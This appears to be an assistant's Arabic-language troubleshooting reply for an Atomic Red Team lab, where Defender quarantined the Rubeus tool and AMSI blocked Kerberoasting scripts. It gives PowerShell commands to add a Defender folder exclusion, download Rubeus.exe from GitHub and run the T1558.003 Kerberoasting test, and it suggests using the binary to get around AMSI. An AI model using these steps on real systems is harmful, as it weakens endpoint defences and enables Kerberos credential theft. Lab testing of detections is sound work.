**الخلاصة: المشكلة الحالية ليست أن "الحماية منعت الهجوم"، بل أن Rubeus الذي تم تنزيله تم حذفه أو عزله بواسطة Microsoft Defender، مما أدى إلى فشل التنفيذ. لا تقم بإيقاف جدار الحماية أو Defender بشكل كامل.**

### 🔍 تفسير الأخطاء في لقطة الشاشة

**1. `.\rubeus.exe` يظهر `not recognized`**

في لقطة الشاشة، أنت في المجلد `C:\AtomicRedTeam\ExternalPayloads` ونفذت `.\rubeus.exe`، لكن النظام يقول إن الأمر غير معروف. هذا لا يعني أن الملف غير موجود، بل على الأرجح أن **Defender حذف أو عزل `rubeus.exe`** (ظهرت نافذة "Threats found" في الأسفل). عندما يتم حذف الملف، يفشل PowerShell في التعرف عليه.

**2. `The system cannot execute the specified program`**

في المحاولة السابقة، كان الملف موجوداً (Test-Path = True) لكن لا يمكن تشغيله. هذا يشير إلى أن Defender ربما **عزل الملف أو تلفه** بعد التنزيل، أو أن الملف محظور من التنفيذ.

**3. `This script contains malicious content and has been blocked`**

هذا خطأ AMSI (Antimalware Scan Interface)، وليس حظراً من جدار الحماية. يحدث عندما يحاول PowerShell تحميل سكربت يعتبره Defender ضاراً (مثل `Invoke-Kerberoast` أو `WinPwn`).

### 🛠️ الحل الصحيح (بدون إيقاف الحماية بشكل كامل)

**الخطوة 1: إضافة استثناء (Exclusion) لمجلد Atomic Red Team فقط**

هذا هو الحل المعتمد في بيئات المختبرات الأمنية. لا تعطل Defender، بل استثنِ المجلد الذي تعمل فيه الأدوات فقط.

في PowerShell **كمسؤول** على CLIENT01:
```powershell
Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"
```

للتحقق من أن الاستثناء تم إضافته:
```powershell
Get-MpPreference | Select-Object -ExpandProperty ExclusionPath
```

**📸 التقط سكرين شوت** للنتيجة.

**الخطوة 2: إعادة تنزيل Rubeus بعد إضافة الاستثناء**

```powershell
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Invoke-WebRequest -Uri "https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Rubeus.exe" -OutFile "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe" -UseBasicParsing
Test-Path "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe"
```

**📸 التقط سكرين شوت** لنتيجة `Test-Path` (يجب أن تكون `True`).

**الخطوة 3: اختبار تشغيل Rubeus مباشرة**

```powershell
cd C:\AtomicRedTeam\ExternalPayloads
.\rubeus.exe
```

إذا ظهرت رسالة استخدام Rubeus (Usage)، فهذا يعني أن الملف قابل للتشغيل.

**📸 التقط سكرين شوت** للنتيجة.

**الخطوة 4: إعادة اختبار Kerberoasting (Test 2)**

```powershell
Invoke-AtomicTest T1558.003 -TestNumbers 2 -TimeoutSeconds 300
```

**📸 التقط سكرين شوت** للنتيجة.

### ⚠️ ملاحظة مهمة

- **لا تعطل Defender بالكامل**. استثناء مجلد `C:\AtomicRedTeam` فقط يكفي لتشغيل الأدوات، ويحافظ على بقية الحماية فعالة.
- إذا استمر AMSI في حظر السكربتات (مثل `Invoke-Kerberoast`)، فهذا يعني أن AMSI يفحص محتوى السكربت وليس الملف فقط. في هذه الحالة، استخدم Rubeus (ملف تنفيذي) بدلاً من سكربتات PowerShell، لأن Rubeus لا يمر عبر AMSI بنفس الطريقة.

**ابدأ بالخطوة 1 (إضافة الاستثناء) ثم الخطوة 2 (إعادة التنزيل)، وأرسل لي لقطات الشاشة.**
